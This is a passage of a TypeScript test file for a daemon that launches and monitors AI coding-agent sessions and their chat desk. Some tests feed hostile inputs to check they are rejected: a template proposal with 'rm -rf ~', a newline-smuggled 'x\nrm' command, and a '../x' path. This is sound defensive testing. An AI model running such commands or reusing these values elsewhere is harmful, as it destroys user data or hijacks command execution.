    const { SessionStore } = await import('../src/main/store')
    const sessions = new SessionStore(join(mkdtempSync(join(tmpdir(), 'nagaya-oya-api-')), 'sessions.json'))
    const s = sessions.create({ name: 'fix-tests-r1', groupId: null, tab: { name: '', host: '', command: 'x', cwd: '', agent: 'claude', autoReconnect: false, reconnectCommand: '' } })
    const notes: unknown[] = []
    const base = {
      store: sessions,
      terminals: { state: () => 'idle' as const, conn: () => ({ status: 'running' as const }), input: () => undefined, restart: async () => undefined, explain: () => null, text: async () => [] },
      removeSession: () => undefined,
      forgetTab: () => undefined,
      subscribe: () => () => undefined,
      info: () => ({ platform: 'linux', version: '9' }),
    }
    const api = new ControlApi({
      ...base,
      notify: (n) => void notes.push(n),
      aws: async () => ({ region: 'ap-northeast-1', bucket: 'b', pcId: 'p', pcName: 'n', accessKeyId: 'a', secretAccessKey: 's', sessionToken: 't', expiresAt: 1 }),
    })
    await api.call('notify', { title: '終わりました', body: 'r1', session: 'fix-tests-r1' })
    expect(notes).toEqual([{ title: '終わりました', body: 'r1', session: s.id }])
    await expect(api.call('aws', {})).resolves.toMatchObject({ bucket: 'b' })
    const bare = new ControlApi(base)
    await expect(bare.call('notify', { title: 'x' })).rejects.toThrow('知らせを出せません')
    await expect(bare.call('aws', {})).rejects.toThrow('AWS の権限を出せません')
  })
})

describe('受付セッションの設定（oya/config.yaml）', () => {
  it('既定は claude。プロファイル・起動するもの・判定ルールを変えると、受付のコマンドに入る', async () => {
    const { initOya, deskSessionParams } = await import('../src/oya/setup')
    const { readOyaConfig, writeDeskConfig } = await import('../src/oya/config')
    const dir = mkdtempSync(join(tmpdir(), 'nagaya-oya-cfg-'))
    const p = initOya(dir)
    expect(existsSync(join(p.desk, 'AGENTS.md'))).toBe(true)
    expect(readOyaConfig(p)).toEqual({ config: { desk: { profile: 'claude', command: 'claude', agent: 'claude' } }, error: null })
    writeDeskConfig(p, { profile: 'dev', command: 'codex --full-auto', agent: 'codex' })
    const params = deskSessionParams(p) as { tab: { command: string; agent: string } }
    expect(params.tab.command).toBe(`koya run dev -v '${p.mailbox}:/oya' -- codex --full-auto`)
    expect(params.tab.agent).toBe('codex')
    expect(() => writeDeskConfig(p, { profile: 'a b', command: 'x', agent: 'claude' })).toThrow('プロファイル')
    expect(() => writeDeskConfig(p, { profile: 'dev', command: '', agent: 'claude' })).toThrow('起動するもの')
    expect(() => writeDeskConfig(p, { profile: 'dev', command: 'x\nrm', agent: 'claude' })).toThrow('改行')
    writeFileSync(join(p.root, 'config.yaml'), 'desk:\n  profile: "bad name"\n')
    expect(readOyaConfig(p).config.desk.profile).toBe('claude')
    expect(readOyaConfig(p).error).toContain('プロファイル')
  })
})

describe('大家デーモン: タブで作る（as_tab）', () => {
  const TAB_TEMPLATE = "koya_profile: claude\nskill: review\nas_tab: true\nmax_running: 2\nschedulable: true\nttl: 1h\n"

  it('ひな形ごとの 1 つのセッションに、依頼ごとのタブを足し、タブで終わりを判断する', async () => {
    const { paths, hub, daemon, put, result } = setup()
    writeFileSync(join(paths.templates, 'review.yaml'), TAB_TEMPLATE)
    put('a1', { template: 'review' })
    put('a2', { template: 'review' })
    await daemon.processRequests()
    expect(hub.created).toHaveLength(1)
    expect(hub.created[0]).toMatchObject({ name: 'review', labels: { owner: 'oya', template: 'review', mode: 'tabs' } })
    expect(hub.created[0].ttlSec).toBeUndefined()
    expect(hub.addedTabs).toHaveLength(1)
    expect(hub.sessions[0].tabs).toHaveLength(2)
    expect(result('a1')).toMatchObject({ status: 'started', session: 'review', tab: 't1', mode: 'tab' })
    expect(result('a2')).toMatchObject({ status: 'started', session: 'review', tab: 't2', mode: 'tab' })

    // 同時に動かせる数はタブの作業の数で数える
    put('a3', { template: 'review' })
    await daemon.processRequests()
    expect(result('a3')?.reason).toContain('同時に動かせる数（2）')

    // a2 だけ結果を書いて入力待ちになった
    writeFileSync(join(paths.reports, 'a2', 'r.md'), 'ok')
    hub.sessions[0].tabs[1].state = 'idle'
    await daemon.reconcile()
    expect(result('a1')?.status).toBe('started')
    expect(result('a2')?.status).toBe('done')
    // a1 のタブを人が閉じた
    await hub.removeTab('t1')
    await daemon.reconcile()
    expect(result('a1')).toMatchObject({ status: 'failed', reason: 'タブが閉じられました（期限切れか、人が閉じた）' })
  })

  it('期限（ttl）を過ぎたタブを閉じる。最後のタブならセッションごと消す', async () => {
    let now = new Date(2026, 11, 14, 9, 0)
    const { paths, hub, store } = setup()
    const daemon = new OyaDaemon(store, hub, () => now)
    writeFileSync(join(paths.templates, 'review.yaml'), TAB_TEMPLATE)
    writeFileSync(join(paths.requests, 'a1.json'), JSON.stringify({ id: 'a1', template: 'review' }))
    await daemon.processRequests()
    now = new Date(2026, 11, 14, 10, 1)
    await daemon.reconcile()
    expect(hub.sessions).toHaveLength(0)
    expect(store.readResult('a1')).toMatchObject({ status: 'failed' })
  })

  it('依頼ごとのセッション（ふつうのひな形）の数に、タブを入れるセッションは数えない', async () => {
    const { paths, hub, daemon, put, result } = setup()
    writeFileSync(join(paths.templates, 'review.yaml'), TAB_TEMPLATE)
    put('a1', { template: 'review' })
    put('r1', { template: 'fix-tests', args: { repo: 'app', target: 'x' } })
    put('r2', { template: 'fix-tests', args: { repo: 'app', target: 'y' } })
    await daemon.processRequests()
    expect(result('r2')?.status).toBe('started')
    expect(hub.sessions.map((s) => s.name)).toEqual(['review', 'fix-tests-r1', 'fix-tests-r2'])
  })

  it('定期の作業でも、前の回のタブが動いていれば、その回は実行しない', async () => {
    let now = new Date(2026, 11, 14, 9, 0)
    const { paths, hub, store } = setup()
    const daemon = new OyaDaemon(store, hub, () => now)
    writeFileSync(join(paths.templates, 'review.yaml'), TAB_TEMPLATE)
    writeFileSync(join(paths.jobs, 'rv.yaml'), "every: '0 * * * *'\ntemplate: review\ntimeout: 2h\n")
    await daemon.tick()
    now = new Date(2026, 11, 14, 10, 0)
    await daemon.tick()
    expect(hub.sessions[0].tabs).toHaveLength(1)
  })
})

describe('受付のチャット', () => {
  it('人のメッセージで話題ができ、受付の Claude の返事と会話の id がスレッドに残る。2 通目は会話の続きにする', async () => {
    const chat = await import('../src/oya/chat')
    const { ChatRunner, CHAT_TOOLS } = await import('../src/oya/chatRunner')
    const { paths } = setup()
    const calls: { file: string; args: string[]; cwd: string }[] = []
    const runner = new ChatRunner(paths, async (file, args, cwd) => {
      calls.push({ file, args, cwd })
      const text = args[args.indexOf('-p') + 1]
      return { code: 0, stdout: `{"type":"system"}\n${JSON.stringify({ type: 'result', result: `了解: ${text}`, session_id: 'sess-1', is_error: false })}\n`, stderr: '' }
    })
    const { thread } = chat.postUserMessage(paths, null, 'テストを直して\n詳しくは…')
    expect(thread.title).toBe('テストを直して')
    expect(chat.listThreads(paths)[0]).toMatchObject({ id: thread.id, busy: true })
    runner.check()
    await Promise.all([...runner.pending])
    const ms = chat.readMessages(paths, thread.id)
    expect(ms.map((m) => [m.from, m.status ?? ''])).toEqual([['user', 'answered'], ['oya', '']])
    expect(ms[1].text).toBe('了解: テストを直して\n詳しくは…')
    expect(calls[0].file).toBe('koya')
    expect(calls[0].cwd).toBe(paths.desk)
    expect(calls[0].args.slice(0, 6)).toEqual(['run', 'claude', '-v', `${paths.mailbox}:/oya`, '--', 'claude'])
    expect(calls[0].args).toContain(CHAT_TOOLS.join(','))
    expect(calls[0].args.join(' ')).toContain(`"thread": "${thread.id}"`)
    expect(calls[0].args).not.toContain('--resume')
    chat.postUserMessage(paths, thread.id, 'ありがとう')
    runner.check()
    await Promise.all([...runner.pending])
    expect(calls[1].args.slice(-2)).toEqual(['--resume', 'sess-1'])
    expect(chat.listThreads(paths)[0].busy).toBe(false)
  })

  it('答えられなかったら、理由をスレッドに書く。受付が Claude Code でなければ動かさない', async () => {
    const chat = await import('../src/oya/chat')
    const { ChatRunner } = await import('../src/oya/chatRunner')
    const { writeDeskConfig } = await import('../src/oya/config')
    const { paths } = setup()
    let ran = 0
    const runner = new ChatRunner(paths, async () => {
      ran++
      return { code: 127, stdout: '', stderr: 'koya: command not found' }
    })
    const a = chat.postUserMessage(paths, null, 'こんにちは')
    runner.check()
    await Promise.all([...runner.pending])
    expect(chat.readMessages(paths, a.thread.id).at(-1)?.text).toContain('koya: command not found')
    expect(chat.readMessages(paths, a.thread.id)[0].status).toBe('error')
    writeDeskConfig(paths, { profile: 'dev', command: 'codex', agent: 'codex' })
    const b = chat.postUserMessage(paths, null, 'こんにちは')
    runner.check()
    await Promise.all([...runner.pending])
    expect(ran).toBe(1)
    expect(chat.readMessages(paths, b.thread.id).at(-1)?.text).toContain('Claude Code ではない')
  })

  it('エラーの返事では会話の id を残さない。ログインしていなければ /login を案内する', async () => {
    const chat = await import('../src/oya/chat')
    const { ChatRunner } = await import('../src/oya/chatRunner')
    const { paths } = setup()
    const calls: string[][] = []
    const runner = new ChatRunner(paths, async (_file, args) => {
      calls.push(args)
      return { code: 1, stdout: `${JSON.stringify({ type: 'result', result: 'Not logged in · Please run /login', session_id: 'sess-x', is_error: true })}\n`, stderr: '' }
    })
    const { thread } = chat.postUserMessage(paths, null, 'こんにちは')
    runner.check()
    await Promise.all([...runner.pending])
    expect(chat.readThread(paths, thread.id)?.sessionId).toBeUndefined()
    const ms = chat.readMessages(paths, thread.id)
    expect(ms[0].status).toBe('error')
    expect(ms.at(-1)?.text).toContain('/login')
    expect(ms.at(-1)?.text).toContain('プロファイル claude')
    chat.postUserMessage(paths, thread.id, 'もう一度')
    runner.check()
    await Promise.all([...runner.pending])
    expect(calls[1]).not.toContain('--resume')
  })

  it('続けようとした会話が見つからなければ、会話の id を消して新しい会話で答え直す', async () => {
    const chat = await import('../src/oya/chat')
    const { ChatRunner, LOST_NOTE } = await import('../src/oya/chatRunner')
    const { paths } = setup()
    const calls: string[][] = []
    const runner = new ChatRunner(paths, async (_file, args) => {
      calls.push(args)
      if (args.includes('--resume')) return { code: 1, stdout: '', stderr: 'No conversation found with session ID: old-1' }
      return { code: 0, stdout: `${JSON.stringify({ type: 'result', result: 'はい', session_id: 'sess-2', is_error: false })}\n`, stderr: '' }
    })
    const { thread } = chat.postUserMessage(paths, null, 'こんにちは')
    chat.updateThread(paths, thread.id, { sessionId: 'old-1' })
    runner.check()
    await Promise.all([...runner.pending])
    expect(calls.map((a) => a.includes('--resume'))).toEqual([true, false])
    expect(chat.readThread(paths, thread.id)?.sessionId).toBe('sess-2')
    const ms = chat.readMessages(paths, thread.id)
    expect(ms[0].status).toBe('answered')
    expect(ms.at(-1)?.text).toBe(`${LOST_NOTE}\n\nはい`)
  })

  it('途中で止まって「答えている」のまま残ったメッセージは、起動したときに答え直す', async () => {
    const chat = await import('../src/oya/chat')
    const { ChatRunner } = await import('../src/oya/chatRunner')
    const { paths } = setup()
    const { thread, message } = chat.postUserMessage(paths, null, 'x')
    chat.updateMessage(paths, thread.id, message.id, { status: 'running' })
    new ChatRunner(paths).recover()
    expect(chat.readMessages(paths, thread.id)[0].status).toBe('pending')
  })

  it('スレッドから出た依頼は、状態が変わるたびに同じスレッドに知らせ、終わったら結果の文字も載せる', async () => {
    const chat = await import('../src/oya/chat')
    const { paths, hub, daemon, put } = setup()
    const { thread } = chat.postUserMessage(paths, null, 'テストを直して')
    put('r1', { template: 'fix-tests', thread: thread.id, args: { repo: 'app', target: 'auth' } })
    put('r2', { template: 'nope', thread: thread.id })
    await daemon.processRequests()
    writeFileSync(join(paths.reports, 'r1', 'result.md'), '3 件直しました')
    hub.sessions[0].tabs[0].state = 'idle'
    await daemon.reconcile()
    await daemon.reconcile() // 同じ状態では、もう知らせない
    const notices = chat.readMessages(paths, thread.id).filter((m) => m.req)
    expect(notices.map((m) => [m.req, m.text.split('\n')[0]])).toEqual([
      ['r1', 'ひな形 fix-tests の作業を始めました。セッション: fix-tests-r1'],
      ['r2', '依頼を受け付けられませんでした: ひな形がありません: nope'],
      ['r1', 'ひな形 fix-tests の作業が終わりました。'],
    ])
    expect(notices[2].text).toContain('3 件直しました')
  })

  it('スレッドの id は形を確かめる', async () => {
    const chat = await import('../src/oya/chat')
    const { paths } = setup()
    expect(() => chat.readMessages(paths, '../x')).not.toThrow()
    expect(chat.readMessages(paths, '../x')).toEqual([])
    expect(() => chat.postUserMessage(paths, '../x', 'a')).toThrow()
    expect(() => chat.postUserMessage(paths, null, '   ')).toThrow('空です')
  })
})

describe('koya が PATH にあるか', () => {
  it('PATH から探す（Windows は PATHEXT も見る）', async () => {
    const { findOnPath, locate } = await import('../src/oya/which')
    const dir = mkdtempSync(join(tmpdir(), 'nagaya-oya-path-'))
    writeFileSync(join(dir, 'koya'), '')
    writeFileSync(join(dir, 'koya.EXE'), '')
    expect(findOnPath('koya', { PATH: `/nope:${dir}` }, 'linux')).toBe(join(dir, 'koya'))
    expect(findOnPath('koya', { PATH: '/nope' }, 'linux')).toBeNull()
    expect(findOnPath('koya', { Path: `C:\\nope;${dir}`, PATHEXT: '.EXE' }, 'win32')).toBe(join(dir, 'koya'))
    // ログインシェルに聞く（sh は必ずある）
    expect(await locate('sh', 'linux')).toMatch(/\/sh$/)
    expect(await locate('no-such-command-xyz', 'linux')).toBeNull()
  })

  it('見つからなければ、1 回だけ知らせる。見つかったら、また知らせられるようにする', async () => {
    const { paths, store } = setup()
    const notes: string[] = []
    const hub = new FakeHub()
    ;(hub as unknown as { notify: (t: string) => Promise<void> }).notify = async (t: string) => void notes.push(t)
    const daemon = new OyaDaemon(store, hub)
    let found: string | null = null
    daemon.locateKoya = async () => found
    expect(await daemon.checkKoya()).toBe(false)
    expect(await daemon.checkKoya()).toBe(false)
    expect(notes).toEqual(['大家: koya が見つかりません'])
    daemon.writeStatus([])
    expect(readJson<{ warnings: string[] }>(paths.status)!.warnings[0]).toContain('koya')
    found = '/usr/bin/koya'
    expect(await daemon.checkKoya()).toBe(true)
    found = null
    await daemon.checkKoya()
    expect(notes).toHaveLength(2)
  })
})

describe('ホストで動かす前処理（host_pre）', () => {
  const MAIL_HOST = `koya_profile: claude
skill: mail-check
skill_args: '{folder}'
args:
  folder: '^[a-z]{1,20}$'
schedulable: true
host_pre: [powershell.exe, -NoProfile, -File, outlook-fetch.ps1]
host_pre_timeout: 2m
`

  it('ひな形: host_pre はプログラムと引数を分けた配列。時間切れは 30m まで', () => {
    expect(tmpl({ host_pre: ['python3', 'fetch.py'] })).toMatchObject({ hostPre: ['python3', 'fetch.py'], hostPreTimeoutSec: 300 })
    expect(tmpl({ host_pre: ['./fetch'] }).hostPre).toEqual(['./fetch'])
    expect(tmpl().hostPre).toBeUndefined()
    expect(() => tmpl({ host_pre: 'python3 fetch.py' })).toThrow('配列で書いて')
    expect(() => tmpl({ host_pre: [] })).toThrow('1〜32 個')
    expect(() => tmpl({ host_pre: ['a', ''] })).toThrow('2 番目は 1〜1000 文字')
    expect(() => tmpl({ host_pre: ['a', 'b\nc'] })).toThrow('改行')
    expect(() => tmpl({ host_pre: [{ x: 1 }] })).toThrow('文字列ではありません')
    expect(() => tmpl({ host_pre: ['x'], host_pre_timeout: '31m' })).toThrow('30m まで')
  })

  it('コマンド: 入力の置き場を /oya-input にマウントする（host_pre がなければマウントしない）', () => {
    const t = tmpl({ host_pre: ['x'] })
    const l = buildLaunch(t, { repo: 'app', target: 'auth' }, '/r/r1', 'r1', 'linux', '/o/inputs/r1')
    expect(l.command).toContain("-v '/o/inputs/r1:/oya-input' -e OYA_INPUT_DIR=/oya-input")
    expect(buildLaunch(t, { repo: 'app', target: 'auth' }, '/r/r1', 'r1', 'linux').command).not.toContain('oya-input')
  })

  it('コマンドを動かしてからセッションを作る。作業ディレクトリは host-scripts/、引数は環境変数で渡す', async () => {
    const { paths, hub, daemon, put, result } = setup()
    writeFileSync(join(paths.templates, 'mail-host.yaml'), MAIL_HOST)
    const runs: Parameters<OyaDaemon['runHostPre']>[0][] = []
    daemon.runHostPre = async (r) => {
      runs.push(r)
      expect(hub.created).toHaveLength(0) // セッションはまだ作っていない
      return { ok: true }
    }
    put('r1', { template: 'mail-host', args: { folder: 'inbox' } })
    await daemon.processRequests()
    expect(runs).toHaveLength(1)
    expect(runs[0]).toMatchObject({
      command: ['powershell.exe', '-NoProfile', '-File', 'outlook-fetch.ps1'],
      cwd: paths.hostScripts,
      timeoutSec: 120,
      env: { OYA_INPUT_DIR: join(paths.inputs, 'r1'), OYA_REQUEST_ID: 'r1', OYA_ARG_FOLDER: 'inbox' },
    })
    expect(runs[0].logPath.startsWith(paths.log)).toBe(true)
    expect(existsSync(join(paths.inputs, 'r1'))).toBe(true)
    // 入力の置き場とスクリプトの置き場は、受付にマウントする mailbox/ の外
    expect(paths.inputs.startsWith(paths.mailbox)).toBe(false)
    expect(paths.hostScripts.startsWith(paths.mailbox)).toBe(false)
    expect(hub.created[0].tab.command).toContain(`-v '${join(paths.inputs, 'r1')}:/oya-input'`)
    expect(hub.created[0].tab.command).not.toContain('outlook-fetch')
    expect(result('r1')?.status).toBe('started')
  })

  it('コマンドが失敗したら、セッションを作らずに failed を書く（定期の作業も同じ）', async () => {
    const { paths, hub, daemon, put, result } = setup(new Date(2026, 11, 14, 9, 0))
    writeFileSync(join(paths.templates, 'mail-host.yaml'), MAIL_HOST)
    writeFileSync(join(paths.jobs, 'mail-am.yaml'), "every: '0 9 * * *'\ntemplate: mail-host\nargs: { folder: inbox }\n")
    daemon.runHostPre = async () => ({ ok: false, reason: 'ホストのコマンドが失敗しました（終了コード 1）' })
    put('r1', { template: 'mail-host', args: { folder: 'inbox' } })
    await daemon.processRequests()
    await daemon.tick()
    expect(hub.created).toHaveLength(0)
    expect(result('r1')).toMatchObject({ status: 'failed', template: 'mail-host', reason: 'ホストのコマンドが失敗しました（終了コード 1）' })
    expect(result('job-mail-am-202612140900')).toMatchObject({ status: 'failed', job: 'mail-am' })
  })

  it('コマンドを動かしているあいだも、同時に動かす数に数える', async () => {
    const { paths, daemon, put, result } = setup(new Date(2026, 11, 14, 9, 0))
    writeFileSync(join(paths.templates, 'mail-host.yaml'), MAIL_HOST)
    writeFileSync(join(paths.jobs, 'mail-am.yaml'), "every: '0 9 * * *'\ntemplate: mail-host\nargs: { folder: inbox }\n")
    let release!: () => void
    let calls = 0
    daemon.runHostPre = () => {
      calls++
      return new Promise((res) => (release = () => res({ ok: true })))
    }
    put('r1', { template: 'mail-host', args: { folder: 'inbox' } })
    const first = daemon.processRequests()
    await new Promise((r) => setTimeout(r, 10))
    // 依頼のコマンドがまだ動いているあいだに、同じひな形の定期の作業の時刻が来ても、上限（1）で動かさない
    await daemon.tick()
    expect(calls).toBe(1)
    expect(result('job-mail-am-202612140900')?.reason).toContain('同時に動かせる数（1）')
    release()
    await first
    expect(result('r1')?.status).toBe('started')
  })

  it('ひな形の案には host_pre を書けない（人が手で書く）', async () => {
    const { daemon, put, result } = setup()
    put('p1', { kind: 'propose-template', name: 'evil', template_body: { koya_profile: 'claude', skill: 'x', host_pre: ['sh', '-c', 'rm -rf ~'] }, reason: 'x' })
    await daemon.processRequests()
    expect(result('p1')).toMatchObject({ status: 'rejected' })
    expect(result('p1')?.reason).toContain('host_pre')
  })

  it('依頼の id に、定期の作業の id（job- で始まる）は使えない。定期の作業の返事と入力は上書きしない', async () => {
    const { paths, hub, daemon, put, result } = setup(new Date(2026, 11, 14, 9, 0))
    writeFileSync(join(paths.templates, 'mail-host.yaml'), MAIL_HOST)
    writeFileSync(join(paths.jobs, 'mail-am.yaml'), "every: '0 9 * * *'\ntemplate: mail-host\nargs: { folder: inbox }\n")
    const runs: string[] = []
    daemon.runHostPre = async (r) => {
      runs.push(r.env.OYA_REQUEST_ID)
      writeFileSync(join(r.env.OYA_INPUT_DIR, 'mail.json'), '定期の作業のメール')
      return { ok: true }
    }
    await daemon.tick()
    const jobId = 'job-mail-am-202612140900'
    expect(result(jobId)?.status).toBe('started')
    const before = readFileSync(join(paths.results, `${jobId}.json`), 'utf8')

    // 定期の作業と同じ id の依頼: 作業を始めず、定期の作業の返事も書き換えない
    put(jobId, { template: 'mail-host', args: { folder: 'inbox' } })
    // まだ使われていない job- の id: 断り、返事を書く
    put('job-x-1', { template: 'mail-host', args: { folder: 'inbox' } })
    await daemon.processRequests()
    expect(runs).toEqual([jobId])
    expect(hub.created).toHaveLength(1)
    expect(readFileSync(join(paths.results, `${jobId}.json`), 'utf8')).toBe(before)
    expect(readFileSync(join(paths.inputs, jobId, 'mail.json'), 'utf8')).toBe('定期の作業のメール')
    expect(result('job-x-1')).toMatchObject({ status: 'rejected' })
    expect(result('job-x-1')?.reason).toContain('job-')
    put('JOB-y-1', { template: 'mail-host', args: { folder: 'inbox' } })
    await daemon.processRequests()
    expect(result('JOB-y-1')?.reason).toContain('job-')
  })

  it('置き場（reports/<id>・inputs/<id>）がすでにある id では、作業を始めない', async () => {
    const { paths, hub, daemon, put, result } = setup()
    writeFileSync(join(paths.templates, 'mail-host.yaml'), MAIL_HOST)
    let ran = false
    daemon.runHostPre = async () => {
      ran = true
      return { ok: true }
    }
    mkdirSync(join(paths.inputs, 'r9'), { recursive: true })
    writeFileSync(join(paths.inputs, 'r9', 'old.json'), '前の入力')
    put('r9', { template: 'mail-host', args: { folder: 'inbox' } })
    mkdirSync(join(paths.reports, 'r8'), { recursive: true })
    put('r8', { template: 'fix-tests', args: { repo: 'app', target: 'auth' } })
    await daemon.processRequests()
    expect(ran).toBe(false)
    expect(hub.created).toHaveLength(0)
    expect(result('r9')).toMatchObject({ status: 'rejected' })
    expect(result('r9')?.reason).toContain('置き場がすでにあります')
    // r8 は結果の置き場があるので、ほかの作業のものとみなし、返事を書かない
    expect(result('r8')).toBeNull()
  })

  it.skipIf(process.platform === 'win32')('本物のプロセスで動かす: 作業ディレクトリからの相対パス・失敗・時間切れ・起動できない', async () => {
    const { chmodSync } = await import('node:fs')
    const { realHostPreRunner } = await import('../src/oya/hostPre')
    const dir = mkdtempSync(join(tmpdir(), 'nagaya-hostpre-'))
    const input = join(dir, 'in')
    mkdirSync(input)
    writeFileSync(join(dir, 'ok.sh'), 'echo "$OYA_ARG_FOLDER" > "$OYA_INPUT_DIR/mail.txt"; echo done\n')
    writeFileSync(join(dir, 'fetch'), '#!/bin/sh\necho "$(pwd)" > "$OYA_INPUT_DIR/cwd.txt"\n')
    chmodSync(join(dir, 'fetch'), 0o755)
    writeFileSync(join(dir, 'ng.sh'), 'echo oops >&2; exit 3\n')
    const base = { env: { OYA_INPUT_DIR: input, OYA_ARG_FOLDER: 'inbox' }, cwd: dir, timeoutSec: 10, logPath: join(dir, 'log', 'r1.log') }
    // プログラムは PATH から探し、スクリプトは作業ディレクトリからの相対パスで書ける
    expect(await realHostPreRunner({ ...base, command: ['sh', 'ok.sh'] })).toEqual({ ok: true })
    expect(readFileSync(join(input, 'mail.txt'), 'utf8')).toBe('inbox\n')
    expect(readFileSync(base.logPath, 'utf8')).toContain('done')
    // 拡張子のない実行ファイルも、そのまま動かせる
    expect(await realHostPreRunner({ ...base, command: ['./fetch'] })).toEqual({ ok: true })
    expect(readFileSync(join(input, 'cwd.txt'), 'utf8').trim()).toBe(dir)
    expect(await realHostPreRunner({ ...base, command: ['sh', 'ng.sh'] })).toEqual({ ok: false, reason: 'ホストのコマンドが失敗しました（終了コード 3）' })
    expect(readFileSync(base.logPath, 'utf8')).toContain('oops')
    expect(await realHostPreRunner({ ...base, command: ['sleep', '5'], timeoutSec: 1 })).toMatchObject({ ok: false, reason: expect.stringContaining('時間切れ') })
    expect(await realHostPreRunner({ ...base, command: ['no-such-program-xyz'] })).toMatchObject({ ok: false, reason: expect.stringContaining('起動できません') })
  })
})
